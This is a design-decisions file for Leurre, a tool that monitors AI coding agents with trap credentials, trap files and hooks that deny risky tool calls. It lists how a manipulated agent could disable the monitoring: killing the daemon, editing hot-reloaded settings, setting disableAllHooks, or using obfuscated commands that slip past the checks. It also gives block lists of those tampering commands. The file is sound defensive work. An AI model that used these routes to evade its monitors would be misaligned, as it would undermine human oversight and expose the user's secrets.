# DECISIONS.md — Leurre's technical choices

> Version 0.1 — December 18, 2026. Each decision follows the format: context → decision → reasons → rejected alternatives → consequences.
> A decision changes only through a new entry that explicitly supersedes it. Last entry: D39 (December 30, 2026).

## Constraints that guide every choice

1. **The hook is called on every agent action**: it must start and respond within a few milliseconds.
2. **Leurre analyzes hostile content** (MCP configs, transcripts): memory safety is mandatory.
3. **A single binary, with no dependencies**, installable without a compiler.
4. **OS-specific sensors** (FUSE, eBPF, ETW, Endpoint Security).
5. **Ship v0 fast** and attract contributors.
6. **A flawless distribution chain.**

---

## D1 — Language: Go

**Decision.** The core is written in **Go** (version 1.25 or later), compiled with `CGO_ENABLED=0` wherever possible.

**Reasons.**
- The two key building blocks of v0 have their most battle-tested libraries in Go: **`hanwen/go-fuse` v2** for FUSE and **`cilium/ebpf`** for eBPF (used by Cilium and Tetragon).
- Trivial cross-compilation to Linux, macOS and Windows; static binary.
- Startup in a few milliseconds, sufficient for the hook.
- Memory-safe language, with built-in fuzzing (`go test -fuzz`) for parsers.
- The most complete release tooling on the market: **GoReleaser** handles cross-compilation, SBOM, signing and packages from a single file.
- Many more potential contributors than Rust in security/infra tooling.

**Rejected alternatives.**
- **Rust**: excellent (safety without a garbage collector, official `windows-rs` for ETW and ProjFS, smaller binaries). Rejected for v0 because `aya` and `fuser` are less battle-tested than their Go equivalents, and development time is longer. **To be reconsidered** if a component must run in a context where the garbage collector is a problem.
- **Python / Node**: startup too slow for a hook, difficult distribution, many dependencies.

**Consequences.**
- On macOS, Endpoint Security and FSKit require a signed system extension: this will be a **small separate Swift component**, whatever the core's language.
- Go's garbage collector is acceptable: FUSE only serves a few trap files.

## D2 — A single binary, several roles

**Decision.** One `leurre` binary with subcommands: `leurre daemon`, `leurre hook <agent> <event>`, `leurre scan`, `leurre drill`, `leurre status`.

**Reasons.** Only one thing to install, sign and verify. The hook remains a **lightweight client** of the daemon.

## D3 — User daemon and communication

**Decision.**
- The daemon runs as a **user service**: `systemd --user` on Linux, `launchd` agent on macOS.
- Communication over a **Unix socket** in `$XDG_RUNTIME_DIR/leurre/` (permissions `0600`), with **client identity verification** (`SO_PEERCRED` on Linux, `getpeereid` on macOS).
- Protocol: **line-delimited, versioned JSON** (`{"v":1,...}`).
- The daemon is restarted automatically (`Restart=always`) and monitored by the **systemd watchdog** (`WatchdogSec`).

**Rejected alternatives.** gRPC (too heavy for this need), **local HTTP server** (attackable from the browser and by the agents themselves, CSRF risks).

## D4 — Hook behavior when the daemon does not respond

**Decision.** Budget of **200 ms** per call. If the daemon does not respond:
- **deny (fail-closed)** for tools capable of sending data out: shell, web requests, MCP calls;
- **allow (fail-open)** for reading and editing local files;
- a clear message to the agent and the user, plus the command to disable Leurre deliberately.

**Refined by D38**: a daemon that runs but does not answer in time also blocks edits.

**Reasons.** With full fail-open, killing the daemon would be enough to disable all protection (threat L1). With full fail-closed, a Leurre crash would block all of the user's work, and they would uninstall it.

## D5 — Detecting trap values without storing them in plaintext

**Decision.**
- Trap values are **never written in plaintext** to disk outside the traps themselves.
- The daemon keeps in memory a **set of HMAC-SHA256 fingerprints** of every **12-character window** of each trap value. The HMAC key is in the system keyring.
- The input to analyze (command, URL, written content, response) is first **normalized**: decoding sequences that look like base64, hexadecimal or URL encoding, plus the reversed version. Then each 12-character window is hashed and compared.
- A match returns the **trap identifier**, and therefore the leak path.

**Reasons.**
- Decoding the input handles every base64 offset, unlike precomputing the encodings of each value.
- The HMAC key is known only to the daemon: a manipulated agent cannot test whether a secret is a trap by hashing it itself (threat A9).
- Cost linear in input size: a few microseconds per call.

## D6 — Trap files: FUSE mounted on decoy directories

**Decision.**
- **`go-fuse` v2**, mounted **directly on decoy directories** (e.g. `~/backup-old/`), **without symlinks**. An `ls -la` reveals nothing.
- On each read, the daemon **holds the request**, reads `/proc/<pid>` (executable, command line, **start time** to avoid reused-PID confusion), walks up to the agent, records, then serves the content.
- If FUSE is not available (no `/dev/fuse`, container): regular files + `inotify`, in a displayed **degraded mode** (read seen, reader unknown).

**Rejected alternatives.** Symlinks to a mount (reveal the trap), bind mount (requires root).

**Consequences.**
- If the daemon dies, the directory returns an error ("transport endpoint is not connected"): this is a tampering signal, surfaced by monitoring.
- **FUSE returns the thread identifier (TID), not the process**: the daemon converts it via the `Tgid` field of `/proc/<tid>/status` before walking up the parent chain.
- **The daemon must never read its own mounts**: go-fuse warns that this can deadlock the program. All collectors explicitly exclude Leurre's mount points.
- A program reading a file on a crashed FUSE mount stays blocked. If the daemon crashes, the monitoring service **aborts the FUSE connection** (`/sys/fs/fuse/connections/<n>/abort`) to release readers. *(Refined by D27: the kernel does it when the daemon dies.)*

## D7 — Hook installation and hardened mode

**Decision.** Two modes.

| | Standard mode (default) | **Hardened mode** (one admin step) |
|---|---|---|
| Claude Code hooks | `~/.claude/settings.json` | **Managed settings** (system `managed-settings.json`) |
| Codex hooks | `~/.codex/config.toml` (to be approved with `/hooks`) | **Managed hooks** (system configuration) |
| Daemon | Same user as the agents | **Dedicated `leurre` system user** |
| A manipulated agent can… | Kill Leurre, remove its hooks (detected) | **Neither**, without admin rights |

**Reasons.** Managed settings have the highest precedence and cannot be modified by the user; Codex marks managed hooks as non-disableable from the interface. An agent running as a normal user cannot kill another user's process. **Hardened mode turns accepted risk R1 (disabling) into a controlled risk, for a single admin step.**

Standard mode is more fragile than it looks: Claude Code **hot-reloads its settings files**, hooks included. An agent that modifies `~/.claude/settings.json` therefore removes the hook immediately, without a restart.

**Verified locations (December 2026).**

| Agent | OS | File |
|---|---|---|
| Claude Code | Linux / WSL | `/etc/claude-code/managed-settings.d/50-leurre.json` |
| Claude Code | macOS | `/Library/Application Support/ClaudeCode/managed-settings.d/50-leurre.json` |
| Claude Code | Windows | `C:\Program Files\ClaudeCode\managed-settings.d\50-leurre.json` |
| Codex | Linux / macOS | `/etc/codex/hooks.json` or `[hooks]` in `/etc/codex/requirements.toml` |
| Codex | Windows | `%ProgramData%\OpenAI\Codex\hooks.json` or `requirements.toml` |

Rules:
- For Claude Code, use the **`managed-settings.d/` directory** (separate file, merged in alphabetical order): never overwrite an existing `managed-settings.json`, for example a company's.
- **Never enable by default** `allowManagedHooksOnly` (Claude Code) or `allow_managed_hooks_only` (Codex): these options disable the user's personal hooks. Offered as a separate option, with an explanation.
- In a company, remotely managed settings (admin console, MDM) **take precedence over local files**: Leurre must check that its hook is actually active (`/status` in Claude Code) and report it if it is not.

**Consequences.** In hardened mode, the FUSE mount must be visible to the user: the `allow_other` option, which requires `user_allow_other` in `/etc/fuse.conf` (done during the admin step). *(Superseded by D36: neither is needed.)*

## D8 — Storage

**Decision.**
- **`modernc.org/sqlite`** (pure-Go SQLite, no cgo), WAL mode.
- **Application-level encryption** of sensitive fields (leak paths, secret locations) with **XChaCha20-Poly1305** (`golang.org/x/crypto`).
- Key in the system keyring (**`zalando/go-keyring`**: Secret Service, Keychain, Credential Manager). On Linux without a keyring: `0600` key file with a warning.

**Rejected alternatives.** SQLCipher (requires cgo, which breaks cross-compilation).

## D9 — Reading configurations

**Decision.**
- JSON: standard library; **JSON with comments** (VS Code configs and derivatives): **`tailscale/hujson`**.
- TOML: **`pelletier/go-toml/v2`**.
- YAML: **`go.yaml.in/yaml/v4`**, maintained by the YAML organization. The old `gopkg.in/yaml.v3` has been archived since April 2025, and `go.yaml.in/yaml/v3` only receives security fixes; v4 is stable and actively developed.
- Bounded reading: maximum size per file, maximum depth, symlinks not followed outside the scope, **fuzzing of every parser in CI**.
- **No dependency on osquery** in v0: `/proc` and the standard library are enough, and osquery is heavy to install.

## D10 — AI definitions and rules

**Decision.** One **purely declarative YAML** definition per AI: config locations by OS, format, paths to MCP servers, permissions, hooks, process signatures. **No expressions or code** in definitions in v0. Tested with **golden files** (one real sample config per agent version → expected result).

**Reasons.** Definitions are the main contribution channel; pure declarative data is easy to review and cannot execute code.

**Planned evolution.** If conditions become necessary: **CEL** (`google/cel-go`), a non-Turing-complete expression language without side effects. **Datalog is dropped**: too heavy for the gain.

## D11 — Graph

**Decision.** In-memory Go structures, breadth-first traversal, weighting according to the Block 1 table. No external engine.

## D12 — Drills

**Decision.**
- Launch: `claude -p --output-format stream-json`, `codex exec --json` (the Codex stream includes commands, file changes, MCP calls and web searches).
- Isolated configuration: **`CLAUDE_CONFIG_DIR`** and **`CODEX_HOME`** point to a temporary copy of the settings, where the "dry-run" hook is installed.
- **`HOME` also points to a temporary directory**, and the drill runs in a **temporary working directory** (never a real repository). Reasons: a reported bug causes `~/.claude/CLAUDE.md` to be loaded even with `CLAUDE_CONFIG_DIR` set, and the project's `.claude/` files are still read from the current directory. An automated test checks, before each series of drills, that no real user file is loaded.
- Codex ignores unapproved hooks: for the drill only, launch with **`--dangerously-bypass-hook-trust`**, intended for one-off automation when the hook's source is verified (here, Leurre just wrote it).
- System managed hooks (including those of hardened mode) remain active during the drill: this is intentional.
- SHA-256 fingerprint of memory files before and after.
- **Exact Clopper-Pearson** 95% confidence interval, more conservative than the "rule of three": **0 successes out of 20 is displayed as "≤ 17%"**.

## D13 — Explanations

**Decision.** By default, **pre-written** explanations (text templates per result type), with no LLM at all. Optionally, `--explain` queries **Ollama locally**, with structured results only.

**Reasons.** Zero dependencies, zero cost, zero injection surface in the default mode.

## D14 — Outputs

**Decision.**
- Readable text (terminal), **JSON with a versioned schema** (automation), **masked Markdown** (sharing).
- **SARIF** for analyzing a repository's configs: direct integration with GitHub Code Scanning and CI.

## D15 — Interface

**Decision.** Terminal first (text output + **`charmbracelet/bubbletea` TUI** in v1). Desktop notifications: D-Bus (`godbus/dbus`) on Linux, `UserNotifications` via the Swift component on macOS. GUI in v2, choice postponed (Wails considered).

**Rejected alternative.** Locally served web dashboard (see D3).

## D16 — eBPF (advanced sensor, v1+)

**Decision.** `cilium/ebpf` with CO-RE; kernel programs in C, generated with `bpf2go`. Hook point on file opening, **filtered in the kernel by an inode table** (only traps are reported). Kernel ≥ 5.8.

**Consequence.** The eBPF programs are licensed **"Dual BSD/GPL"** (required for certain kernel functions); the rest of the project remains under Apache-2.0.

## D17 — Build, signing and distribution

**Decision.**
- **GoReleaser**: cross-compilation, checksums, **SBOM (syft)**, **keyless cosign signing** via the GitHub Actions OIDC identity.
- **SLSA level 3 provenance** (`slsa-github-generator`).
- Reproducible builds: `-trimpath`, `CGO_ENABLED=0`, fixed timestamps.
- Distribution: GitHub releases, Homebrew tap, `.deb` / `.rpm` packages (nfpm). **Never `curl | bash`** in the documentation.

## D18 — CI and hygiene

**Decision.** GitHub Actions with actions **pinned by SHA**; `golangci-lint`, `go test -race`, **`govulncheck`**, parser fuzzing, vulnerable lab in Docker Compose, **OpenSSF Scorecard**, Renovate for dependency updates.

## D19 — License

**Decision.** **Apache-2.0** (core), "Dual BSD/GPL" (eBPF programs only).

**Reasons.** Permissive license with a patent clause, accepted by companies, which encourages adoption and contributions.

**Rejected alternative.** AGPL: protects against closed commercial reuse, but strongly hinders enterprise adoption.

---

## List of allowed dependencies (v0)

| Need | Dependency |
|---|---|
| FUSE | `github.com/hanwen/go-fuse/v2` |
| SQLite | `modernc.org/sqlite` |
| Encryption | `golang.org/x/crypto` |
| Keyring | `github.com/zalando/go-keyring` |
| JSON with comments | `github.com/tailscale/hujson` |
| TOML | `github.com/pelletier/go-toml/v2` |
| YAML | `go.yaml.in/yaml/v4` |
| CLI | `github.com/spf13/cobra` |
| System | `golang.org/x/sys` |
| Desktop notifications (D15, D33) | `github.com/godbus/dbus/v5` |

Any new dependency must be justified in an entry in this file.

## D20 — Response analysis in Claude Code

**Decision.** The `Stop` hook reads the **`last_assistant_message`** field (present since Claude Code 2.1.47), **never the transcript file**: reported bugs show that the `Stop` hook can run before the last response is written to the transcript.

**Limit.** The `Stop` hook runs **after** the response is displayed: a booby-trapped image may already have been loaded. The `PreToolUse` hook does not receive the text of the current response. Image leakage (A2) is therefore detected, not prevented, in Claude Code.

## D21 — Windows (v2): ProjFS

**Decision.** Windows trap files will use **ProjFS**. Each callback receives `TriggeringProcessId` and `TriggeringProcessImageFileName`. We subscribe to the **`PRJ_NOTIFICATION_FILE_OPENED`** notification, which arrives on every open, even when the file is already cached.

**Consequence.** ProjFS is a Windows feature disabled by default, to be enabled **once with admin rights** (`Enable-WindowsOptionalFeature -FeatureName Client-ProjFS`). Outside hardened mode, Windows has no read attribution.

## D22 — Development environment and AI tooling

**Context.** v0 is Linux-only (FUSE, `/proc`, `SO_PEERCRED`), but the main development machine runs Windows. Development is largely done with Claude Code, so the project rules must be enforced by tooling, not only stated in `CLAUDE.md`.

**Decision.**
- Development happens in **WSL Ubuntu**, repository at `~/leurre`. FUSE works there (`/dev/fuse`, `fusermount3`).
- `scripts/setup-dev.sh` installs the toolchain under `$HOME`, with no sudo: Go in `~/.local/go` (tarball SHA-256 checked against the official go.dev listing), and pinned versions of `gopls`, `govulncheck` and `golangci-lint` in `~/go/bin`.
- `scripts/check.sh` is the single "done" gate: gofmt, `CGO_ENABLED=0` build, vet, `go test -race` (the only step with cgo on), golangci-lint, govulncheck, `check-deps.sh`, `check-secrets.sh`.
- The **"List of allowed dependencies" table below is the source of truth**. `scripts/check-deps.sh` checks that go.mod's direct requirements are in it, and that the `CLAUDE.md` list and the depguard allowlist in `.golangci.yml` match it.
- Rules enforced by lint: depguard (allowed modules; no `os/exec` or network in collectors and definitions), forbidigo (no HTTP server, rule 3; no raw prints).
- Claude Code configuration is versioned in `.claude/`:
  - hooks deny non-allowed `go get`, `curl | sh` and access to real secret stores, and gofmt edited Go files;
  - path-scoped rules, skills and subagents;
  - official plugins `gopls-lsp`, `security-guidance` and `claude-md-management`.
- CI (GitHub Actions) runs the same checks, with actions pinned by SHA (D18).

**Reasons.** The same checks run on every machine and in CI. A rule broken by mistake fails fast, before review. Dev tools (golangci-lint, govulncheck, gopls) are not module dependencies: they never appear in `go.mod` and are not subject to rule 9.

**Rejected alternatives.** Developing on Windows and running Go through `wsl.exe` (slow file access through `/mnt/c`, and gopls would need a Windows Go cross-configured for Linux). A Docker dev container (heavier, and FUSE inside containers needs extra privileges).

**Consequences.** The Windows copy of the repository (`Desktop\Leurre`) is no longer used. `security-guidance` sends diffs to an Anthropic model for review: acceptable for development (Claude Code already sees the code), but it is development tooling only and never part of Leurre's runtime (rule 5 is unaffected).

**Addendum (December 18, 2026, no change of meaning).**
- The tooling now also includes:
  - the official plugins `pr-review-toolkit` and `claude-security`;
  - hooks that secret-scan every edited file and the staged content before `git commit`, plus a session-start orientation hook;
  - the workflow skills `/implement`, `/review-change`, `/commit` and `/security-audit`;
  - `docs/ROADMAP_V0.md`.
- The hooks are unit-tested (`scripts/test-claude-hooks.sh`, run by `check.sh` and CI).
- Like `security-guidance`, `claude-security` sends code to an Anthropic model: development only, never part of Leurre's runtime.

**Addendum (December 20, 2026, no change of meaning).**
- The Bash guard parses commands instead of matching raw text. It also covers process and command substitution, `go install`/`go run`/`-replace` of a non-allowed module, agent credential files, Windows home directories under `/mnt`, and `git add … && git commit` in one command.
- A full `scripts/check.sh` pass records a hash of the working tree (`scripts/tree-hash.py`, stored in `.git/`). Committing code requires that hash to match, so the "done" gate is checked rather than remembered.
- The guard is a seat belt against mistakes, not a sandbox: an obfuscated command, or a script that hides what it does, can still pass.

## D23 — Details of trap-value matching

**Context.** Implementing D5 (`internal/match`) raised points it leaves open: text shared by all credentials, nested encodings, hostile input, and cost. D5 stays valid; this entry completes it.

**Decision.**
- Only windows made entirely of **visible ASCII characters** are fingerprinted and searched. A trap value without such a window is refused.
- **Boilerplate** (vendor prefix, PEM header) is declared with the trap, and the windows inside it are not registered.
- Encodings are decoded up to **3 levels** deep, at every alignment, across line breaks.
- All decoded data together is limited to 16 times the input plus 64 KiB. Beyond that, the result is marked **incomplete**, and the caller must treat the input as unanalyzed, never as clean.
- Reversal: fingerprints of the reversed windows are stored too, instead of hashing a reversed copy of the input. Reversed input is still decoded.

**Reasons.**
- Credentials contain no spaces or binary data. Skipping those windows avoids most of the work on ordinary text.
- Some vendor prefixes are longer than 12 characters: without the boilerplate rule, every real key of that vendor would raise a critical alert (L6).
- Without a limit, nested encodings would let an attacker stall the daemon (L14).

**Measured** (December 20, 2026, development machine, one core per call): 200-byte command 0.03 ms; 64 KiB of source code 2 ms; 64 KiB of dense base64 or hexadecimal 28 to 38 ms. D5's "a few microseconds per call" was too optimistic.

**Rejected alternatives.** A fast non-HMAC filter before the HMAC: it would keep a second, weaker derivative of the trap values in memory (rule 2) for a gain the 200 ms budget does not need.

**Consequences.** Cost grows with size: about 1 MiB of dense data would exceed the hook budget, so the hook must bound what it sends (M3). A trap value split by spaces or line breaks into pieces shorter than 12 characters is not detected (R3).

## D24 — Details of the daemon socket and protocol

**Context.** Implementing D3 (`internal/ipc`, M2) raised points it leaves open: what happens without `$XDG_RUNTIME_DIR`, how a second daemon or a leftover socket is handled, how much a client may send, how the daemon resists a flood of connections from a process of the same user, and what the systemd watchdog actually proves. D3 stays valid; this entry completes it.

**Decision.**
- **Location.** Socket `$XDG_RUNTIME_DIR/leurre/leurre.sock`. If the variable is unset or relative, the daemon and its clients **fail with a clear error**; there is no fallback such as `/tmp`. A path longer than the 107 bytes a Unix socket address can hold is refused explicitly.
- **Directory.** Created with mode `0700`. An existing one is accepted only if `lstat` shows a real directory (not a symlink), owned by the daemon's UID, with mode exactly `0700`.
- **Single instance.** The daemon holds an exclusive `flock` on `leurre/daemon.lock` for its lifetime. With the lock held, a socket left at the path belongs to a dead daemon and is replaced; any other file type at that path is refused, never deleted.
- **Socket mode.** `0600`, set right after `listen` (no window: the directory is already `0700`). The socket is removed on clean shutdown.
- **Peers.** `SO_PEERCRED` UID must be the daemon's own UID or one given with `leurre daemon --allow-uid <uid>` (repeatable, hardened mode). *(Option superseded by D36.)* The daemon's own UID is always accepted, because the watchdog pings the socket. A rejected peer gets one `peer_rejected` line and the connection is closed; only its UID and PID are logged.
- **Protocol.** One JSON object per `\n`-terminated line, at most **512 KiB** including the newline, valid UTF-8. `"v"` is checked first, so another version is answered `unsupported_version` rather than `malformed`. Field names must match exactly (`encoding/json` alone would accept any case) and appear once; unknown fields, trailing data, unknown request types and request IDs longer than 64 characters or outside visible ASCII are rejected. In responses, error codes must be known and every printable field is plain ASCII, so a client never prints escape sequences. Error messages never echo request content. v1 request types: `ping`, `status`.
- **Client.** `ipc.Call` **requires a context deadline** (an unbounded call could outlive the agent's hook timeout, which fails open). Before sending, it checks the socket directory (owner, mode `0700`, no symlink) and reads the **server's** `SO_PEERCRED`: the daemon must run as the expected user (the caller in standard mode; the `leurre` user in hardened mode, once its socket location is decided). It returns no error **only** when the daemon answered `ok`; a refusal (`busy`, `peer_rejected`, `internal`…) is an error too.
- **Limits.** At most **32** connections served at once. A connection over the limit waits up to **50 ms** for a slot in its own goroutine (at most 32 such waiters, beyond that `busy` at once), so the accept loop never stalls. Each connection has a **2 s** read deadline per line, at most **16** requests and a total lifetime of **10 s**. Out of file descriptors, the accept loop backs off (5 ms to 1 s) instead of exiting. Refused connections are logged, at most once every 10 s, with their count.
- **Handler failures.** A panic or an inconsistent response in a request handler is answered `internal`; the daemon keeps running. Logs name the request type and the peer PID, never the content.
- **Shutdown.** Cancellation closes only the accepting socket; open connections are closed and drained, and only then are the socket file and the instance lock released. `STOPPING=1` is sent when shutdown begins.
- **systemd.** `Type=notify`: `READY=1` after `listen`. `WATCHDOG=1` is sent every half interval **only after a self-check**: the socket path still holds the inode this daemon bound, and a `status` request through it is answered with this daemon's own PID. A daemon that no longer answers, or whose socket was replaced by another process, stops pinging and is restarted, and the restarted daemon takes the path back under the lock. A `WATCHDOG_USEC` that is set but invalid is logged as an error. The unit file (`packaging/systemd/leurre.service`) also sets `RestrictAddressFamilies=AF_UNIX`: systemd itself forbids the daemon any network socket (rule 5).
- `golang.org/x/sys` (already allowed) is pinned at **v0.47.0**, the last release that still accepts Go 1.25; later ones require Go 1.26.

**Reasons.**
- A guessable shared path in `/tmp` can be created first by another user, who would then receive the hook's requests. `$XDG_RUNTIME_DIR` is per-user and `0700` by specification.
- The ownership and mode check stops a daemon from trusting a directory prepared by someone else; refusing a non-socket file avoids deleting user data on a bad path.
- A lock, rather than "try to connect, else delete", has no race between two daemons starting together.
- A process of the same user can always connect: the limits bound how much daemon time it can take (memory per line, connection slots, held connections). The short wait absorbs bursts of hook calls while slots are released.
- A watchdog fed by a timer alone would prove only that a goroutine runs, not that the hook can be answered, nor that the hook reaches this daemon rather than an impostor (L16).
- Exact field names, no duplicates and valid UTF-8 guarantee that every reader of a message (matcher, logs, a non-Go client) sees the same values; this matters once M3 sends tool payloads.

**Rejected alternatives.**
- Fallback to `/tmp/leurre-<uid>`: works without a session, but needs defenses against pre-creation and is never needed under `systemd --user`.
- Rejecting extra connections immediately: under 64 parallel hook calls, a few got `busy` while slots were being released.
- Waiting for a slot inside the accept loop: a flood of connections would delay every later hook call by 50 ms each.
- Abstract Unix socket (no file): not protected by file permissions; any process in the network namespace can connect.

**Consequences.**
- The hook (M3) must treat any `Call` error ("no runtime directory", "daemon not running", `busy`, wrong server user, timeout) as an unanswered daemon and apply D4.
- In standard mode every process of the user is an accepted peer, including a manipulated agent. Request types added later (M3, M4) must not let a peer test whether a value is a trap (A9): they return only what the hook needs.
- Measured (December 21, 2026, development machine): a `status` round trip including the dial takes about 0.15 ms.
- Hardened mode is not solved by this entry: see D36.

## D25 — Claude Code hook protocol and decisions

*Refined by D38 (a daemon that does not answer) and D39 (which commands count as a write).*

**Context.** M3 implements D4 and D20 for Claude Code. The current hooks reference (checked on December 21, 2026, Claude Code 2.1.353; see "Verifications performed") shows that **a hook that fails lets the tool call run**: a timeout, a crash, an exit code other than 0 or 2, or invalid JSON all count as "no opinion". Only `"onFailure": "block"` on the hook entry (Claude Code ≥ 2.1.295) turns a failure into a refusal. It also shows that the set of tools changes between releases (MultiEdit removed, Task renamed Agent, Glob/Grep run as Bash on Linux, new tools such as Monitor, REPL or SendMessage), so a list of fields to inspect would go stale. D4 and D20 stay valid; this entry completes them.

**Decision.**
- **Commands.** `leurre hook claude-code pre-tool-use | stop | subagent-stop`. Installed (M12) in exec form (absolute `command` plus `args`, no shell), `matcher: "*"`, `"timeout": 5` (seconds) and **`"onFailure": "block"`**. The hook keeps its own budget of 200 ms (D4); Claude Code's timeout only catches a hook that hangs.
- **Output.** A refusal is the JSON `hookSpecificOutput` with `permissionDecision: "deny"` and a reason, on stdout with exit code 0. The hook **never answers `allow`**, which would skip the user's permission prompts: "no objection" is exit 0 with no output. Stop and SubagentStop only ever print a `systemMessage` (shown to the user, does not make Claude continue) and never exit 2.
- **What is inspected.** Every string inside `tool_input`, whatever the tool, with its JSON path (for example `tool_input.command`). The hook reads at most 8 MiB from stdin and sends at most **128 KiB** of strings to the daemon; anything cut off makes the analysis incomplete (D23). For Stop and SubagentStop, only `last_assistant_message` (D20). `transcript_path` is never read.
- **Logged paths carry no content.** A field path keeps an object key only if it looks like a field name (at most 32 lowercase letters or `_`); any other key becomes `<key>` (the key itself is inspected as a value), and paths are capped at 240 bytes (`.<deep>`). The daemon re-applies this rule before logging a path, since any local process can send a check. M4 must therefore generate trap values that always contain a digit or a capital letter.
- **Where the checks run.** Trap matching and the checks on shell commands run in the daemon, which holds the HMAC key (D5), knows its own PID and paths, and answers with a decision and a generic reason, **never a trap ID** (the client could otherwise use it as an oracle, A9). The daemon logs the trap ID, the field path, the agent, the tool and the decision, never content. The hook itself checks only edits of Claude Code settings files (below), so that this check holds even when the daemon is down.
- **Fail behavior (D4) by tool.** If the daemon does not answer in time, or the analysis is incomplete: allowed only for a fixed list of local tools: `Read`, `Write`, `Edit`, `MultiEdit`, `NotebookEdit`, `Glob`, `Grep`, `LS`, `TodoWrite`, `TaskCreate`, `TaskGet`, `TaskList`, `TaskUpdate`, `Agent`, `Task`, `AskUserQuestion`, `ExitPlanMode`, `EnterPlanMode`, `SubagentHandback`. **Everything else is denied**, including Bash, PowerShell, web tools, MCP tools and any tool Claude Code adds later. `Agent` is on the list because a subagent's own tool calls go through the same hook.
- **Trap value found** in any field of any tool: deny, whatever the tool (a write to a file is A6).
- **Anti-tampering, shell (L1, L12).** The daemon checks every field of tools outside the local list (and command-like fields of the others), after removing quotes and backslashes and collapsing `//` and `/./`. Denied:
  - stopping the daemon: `kill`/`pkill`/`killall`/`skill` with an argument naming `leurre`, its PID (numeric value), a computed PID (`$((`), `-1`, or `-u` (every process of the user); a `pkill`/`pgrep`/`killall -r` pattern that, compiled as a regex, matches Leurre's process name or command line; `systemctl stop/disable/mask/kill/restart/edit/revert/isolate` of a unit naming Leurre or a glob matching `leurre.service`;
  - running `leurre hook` by hand (a trap oracle, A9), and any command naming `leurre.sock` or Leurre's runtime directory (absolute, `$XDG_RUNTIME_DIR/leurre`, `/run/user/…/leurre`);
  - a write (`rm`, `mv`, `cp`, `ln`, `tee`, `dd`, `install`, `sponge`, `sed -i`, `awk`, `ed`, `vim`, `patch`, `rsync`, `tar`, `git`, an interpreter such as `python3`, or any output redirection) naming one of Leurre's files or `leurre.service`;
  - a write naming a Claude Code settings file: a path through `.claude/settings`, a managed settings file, `CLAUDE_CONFIG_DIR`, or a bare `settings.json`/`settings.local.json` (the shell may be inside `.claude`: Claude Code keeps the working directory between calls). `.vscode/settings.json` and similar stay allowed.
- **Anti-tampering, settings edits (L12).** In the hook process, for an `Edit`, `MultiEdit` or `Write` of a Claude Code settings file (path checked as given and with symlinks resolved; `tool_input.file_path` is kept whole outside the 128 KiB budget so that padding cannot hide it):
  - denied if the result sets `disableAllHooks: true`, **whatever the file** (it switches off the hooks of the other files);
  - denied if any Leurre entry of the current file is not still present **unchanged**: each entry is compared as a canonical fingerprint of its event, matcher and whole hook object (command, args, timeout, onFailure), so changing the matcher, the event, the binary path or `onFailure` counts as removing it;
  - denied if the result is not valid JSON or its `hooks` section has the wrong shape, when the file had Leurre entries; keys are matched exactly, as Claude Code does (`HOOKS` is not `hooks`);
  - denied if the edit cannot be reproduced exactly (`old_string` absent, or ambiguous without `replace_all`), the payload was cut, or the file cannot be read (not a regular file, too large). The file is `stat`-ed before it is opened, so a device is never opened.
  Other edits of settings files are allowed.
- **Hook errors become answers.** An unknown agent or event, a wrong argument count, a payload that cannot be read (with distinct messages for "larger than 8 MiB" and "not read in time"), or a panic: deny for `PreToolUse`, `systemMessage` for the other events, exit 0. When the daemon is down, local tools go on with a `systemMessage` saying the call was not checked. A **busy** daemon (all connection slots taken) gets one retry, then a deny for **every** tool, local ones included: a flood must not turn into unchecked writes (L15). Only a failure to write stdout is left to `onFailure: block`.
- **Request size.** The hook also budgets the encoded size of field paths (160 KiB) so that a check request always fits one IPC line (D24); the client returns at once if it does not.
- **Responses.** A trap value in `last_assistant_message`: critical alert, "detected, not prevented". An external image URL (Markdown or HTML image pointing to `http(s)://` or `//`) without a trap value: **warning**, not critical (decided with the user: external images are common in legitimate answers, L6).
- Until M4 creates trap values, the daemon starts with an **empty trap set** (with a random key that lives in memory only); tests inject their own traps.

**Reasons.**
- `onFailure: block` is the only way to make "kill or crash the hook" fail closed; the hook's own D4 logic covers "kill the daemon".
- Scanning every string keeps up with new tools and with MCP tools whose argument shape is unknown.
- Deny-by-default for unknown tools: a new outbound tool would otherwise fail open.
- Not returning trap IDs to the client: any local process of the user can talk to the daemon (D24).
- The settings check must run without the daemon, because with the daemon down local edits are allowed.

**Rejected alternatives.**
- Exit code 2 with a message on stderr: works, but JSON is the documented, structured form, and exit 2 on Stop would force Claude to continue.
- Inspecting a fixed list of fields per tool: stale within a few releases.
- Blocking every edit of settings files: also blocks legitimate requests such as adding a permission rule.
- Treating every external image as critical: alert fatigue (L6).

**Consequences.**
- The check on shell commands works on the text of the command: an obfuscated command (variables, encodings, a script written first, a hard link made from inside `.claude`) can get past it, and it denies some harmless commands (a bare `settings.json` written by `sed -i` in another project; any command naming Leurre's runtime directory). Two `Edit` calls made in parallel are each checked against the same current file. It is a seat belt; the daemon's heartbeat and fingerprints (M10) detect what gets through, and hardened mode prevents it (R1).
- With `onFailure: block`, a broken Leurre binary blocks every tool, including reads. The message tells the user how to remove the hook deliberately.
- Verified with a real session (see "Verifications performed"): `disableAllHooks` in a project or local file switches off the user file's hooks, so it is refused everywhere; `Edit` matches quotes loosely, so an edit that cannot be reproduced byte for byte is refused on files with Leurre entries (a harmless edit relying on that normalization is refused too).
- A payload over 8 MiB is denied even for a local tool, because its tool name is not read before the limit.
- Reported bugs where a `deny` was ignored (some MCP and ExitPlanMode cases, older versions) mean deny enforcement must be retested on each supported Claude Code version (lab, M13).
- The roadmap item "trap value or external image URL → critical alert" becomes "trap value → critical, external image → warning".


## D26 — Trap values derived from a master key

**Context.** M4 creates the trap values. The daemon must rebuild its fingerprints (D5) at every start, so it needs every trap value, yet rule 2 forbids keeping a value anywhere but in the trap itself, and the database comes only in M8. D5 and D8 put "a key" in the keyring without saying how the HMAC key, the trap values and the store relate. Decided with the user (December 21, 2026): values are derived, not stored; v0 formats are AWS, GitHub, GitLab, Anthropic, OpenAI, Stripe, Slack and npm.

**Decision.**
- **One master key**: 32 random bytes (`crypto/rand`), stored in the system keyring through `go-keyring` (service `leurre`, account `master-key`, base64), each call bounded by a 3 s timeout (a locked or absent Secret Service must not hang the daemon). Without a usable keyring (headless Linux, WSL without Secret Service): a key file `$XDG_DATA_HOME/leurre/master.key` (default `~/.local/share/leurre`), directory `0700`, file `0600` created with `O_EXCL`, owner and mode checked at every read, symlinks refused. The fallback is a **visible warning**: daemon log at start and `leurre status`.
